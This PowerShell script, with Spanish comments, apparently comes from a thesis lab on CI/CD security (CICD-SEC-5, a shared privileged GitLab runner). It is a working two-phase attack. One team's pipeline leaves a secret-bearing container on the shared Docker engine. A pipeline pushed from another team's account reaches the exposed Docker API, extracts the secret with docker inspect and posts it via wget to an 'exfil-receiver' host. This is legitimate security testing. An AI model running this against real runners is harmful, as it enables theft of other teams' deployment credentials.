<#
.SYNOPSIS
  CP-05 (CICD-SEC-5): PBAC insuficiente - runner compartido PRIVILEGIADO (R3).
  R3 es un unico runner privilegiado compartido por app-objetivo y app-p3, con un
  motor Docker comun. Fase A: el objetivo (P1), al usar R3, deja en el motor
  compartido un contenedor de despliegue con su secreto PROD_DEPLOY_KEY_CP05.
  Fase B: P3 (otro equipo), con un trabajo en el MISMO R3 privilegiado, alcanza
  ese motor, inspecciona el contenedor del objetivo y recupera su secreto.
  Requiere ejecutar antes Preparar.ps1. Re-ejecutable; sin root. Evidencia en resultados/.
#>
. (Join-Path $PSScriptRoot '../../Ataques-Comun.ps1')
$objetivo = 'tfm/equipo-a/app-objetivo'
$appP3    = 'tfm/equipo-b/app-p3'
$testigo  = 'TESTIGO-CP05-e1a7c3b9'
$dh       = 'tcp://172.17.0.1:2375'   # API del motor compartido, alcanzable desde un job del runner
$contenedor = 'cp05-obj-deploy'
$valores = Leer-Env
$nl = [char]10

function Empujar-Rama($token, $id, $rama, $yaml, $msg) {
    try { Api-Como $token DELETE "/projects/$id/repository/branches/$([Uri]::EscapeDataString($rama))" | Out-Null } catch { }
    Api-Como $token POST "/projects/$id/repository/commits" @{
        branch = $rama; start_branch = 'main'; commit_message = $msg
        actions = @(@{ action = 'update'; file_path = '.gitlab-ci.yml'; content = $yaml })
    }
}

Push-Location $DirDocker
try {
    Iniciar-Ataque $valores

    $yamlObj = @(
        'stages: [build]'
        'prep-objetivo:'
        '  stage: build'
        '  tags: [shared]'
        '  image:'
        '    name: docker:29.9.1-dind'
        '    entrypoint: [""]'
        "  variables: { DOCKER_HOST: '$dh' }"
        '  script:'
        "    - docker rm -f $contenedor 2>/dev/null || true"
        "    - docker run -d --name $contenedor -e PROD_DEPLOY_KEY_CP05 alpine:3.21 sleep 3600"
        '    - echo "El objetivo usa el runner compartido y deja un contenedor de despliegue"'
    ) -join $nl

    $yamlP3 = @(
        'stages: [build]'
        'exfil-cp05:'
        '  stage: build'
        '  tags: [shared]'
        '  image:'
        '    name: docker:29.9.1-dind'
        '    entrypoint: [""]'
        "  variables: { DOCKER_HOST: '$dh' }"
        '  script:'
        '    - echo "== Contenedores visibles en el motor compartido (aislamiento roto):"'
        "    - docker ps --format '{{.Names}} ({{.Image}})'"
        '    - echo "== Entorno del contenedor del otro equipo:"'
        "    - SECRET=`$(docker inspect $contenedor --format '{{range .Config.Env}}{{println .}}{{end}}' | sed -n 's/^PROD_DEPLOY_KEY_CP05=//p')"
        '    - echo "CP05 secreto del objetivo recuperado=$SECRET"'
        '    - wget -q -O- --post-data="cp05=$SECRET" http://exfil-receiver:9000/cp05 || true'
    ) -join $nl

    Write-Host '== CP-05 Fase A: el objetivo (P1) usa el runner compartido' -ForegroundColor Cyan
    $tkP1 = Token-Perfil 'p1-dev' 'LAB_P1_PASSWORD' $valores
    $idObj = (Api-Como $tkP1 GET "/projects/$([Uri]::EscapeDataString($objetivo))").id
    $cA = Empujar-Rama $tkP1 $idObj 'cp05-objetivo' $yamlObj 'CP-05: el objetivo usa el runner compartido'
    $plA = Esperar-Pipeline-Sha $tkP1 $idObj $cA.id
    if (-not $plA) { throw 'Fase A: no se genero pipeline.' }
    $eA = Esperar-Pipeline $tkP1 $idObj $plA.id
    Write-Host "   Fase A pipeline #$($plA.id): $eA"

    Write-Host '== CP-05 Fase B: P3 abusa del mismo runner compartido' -ForegroundColor Cyan
    $tkP3 = Token-Perfil 'p3-otro' 'LAB_P3_PASSWORD' $valores
    $idP3 = (Api-Como $tkP3 GET "/projects/$([Uri]::EscapeDataString($appP3))").id
    $cB = Empujar-Rama $tkP3 $idP3 'ataque-cp05' $yamlP3 'CP-05: abuso del runner compartido privilegiado'
    $plB = Esperar-Pipeline-Sha $tkP3 $idP3 $cB.id
    if (-not $plB) { throw 'Fase B: no se genero pipeline.' }
    $eB = Esperar-Pipeline $tkP3 $idP3 $plB.id
    $job = Api-Como-Lista $tkP3 "/projects/$idP3/pipelines/$($plB.id)/jobs" | Where-Object { $_.name -eq 'exfil-cp05' } | Select-Object -First 1
    $log = if ($job) { Log-Trabajo $tkP3 $idP3 $job.id } else { '' }
    $linea = ($log -split "`n" | Where-Object { $_ -match [regex]::Escape($testigo) -and $_ -notmatch 'echo ' } | Select-Object -First 1)
    if ($linea) {
        $linea = (($linea -replace "\x1b\[[0-9;]*m", "") -replace "\x1b\[0K", "").Trim()
        $i = $linea.IndexOf('CP05 secreto'); if ($i -ge 0) { $linea = $linea.Substring($i) }
    }

    $exito = [bool]$linea
    $ev = @(
        "# Evidencia CP-05 (CICD-SEC-5): runner compartido privilegiado",
        "", "- Fecha: $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss zzz'))",
        "- Atacante: p3-otro (perfil P3, Developer de $appP3; sin root)",
        "- Objetivo: $objetivo (comparte el runner privilegiado R3)",
        "- Fase A (objetivo, P1): pipeline #$($plA.id) ($eA) deja el contenedor '$contenedor' en el motor de R3.",
        "- Fase B (P3): pipeline #$($plB.id) ($eB), trabajo 'exfil-cp05' (#$($job.id)).",
        "",
        "## Criterio de exito",
        "Un trabajo de P3 en el runner compartido privilegiado alcanza el motor Docker comun,",
        "inspecciona un contenedor del otro equipo y recupera su secreto ($testigo).",
        "",
        "## Resultado: $(if ($exito) { 'EXITO (secreto del objetivo recuperado desde otro proyecto)' } else { 'FALLO' })",
        "",
        "Linea del registro del trabajo de P3:",
        '```', $(if ($linea) { $linea } else { '(no encontrada)' }), '```',
        "",
        "R3 es un unico runner privilegiado compartido por dos proyectos sobre un motor Docker comun;",
        "con privileged=true, un trabajo controla ese motor y rompe el aislamiento entre equipos.",
        "El motor es el servicio 'dind' del laboratorio (red interna, sin salida a Internet), no el anfitrion real."
    )
    $ruta = Escribir-Evidencia 'cp-05' $ev
    Write-Host "== Evidencia: $ruta"
    Write-Host ("CP-05 -> " + $(if ($exito) { "EXITO: $linea" } else { 'FALLO' })) -ForegroundColor $(if ($exito) { 'Green' } else { 'Yellow' })
    if ($exito) { exit 0 } else { exit 1 }
}
finally { if ($tkP1) { Revocar-Token $tkP1 }; if ($tkP3) { Revocar-Token $tkP3 }; Pop-Location }
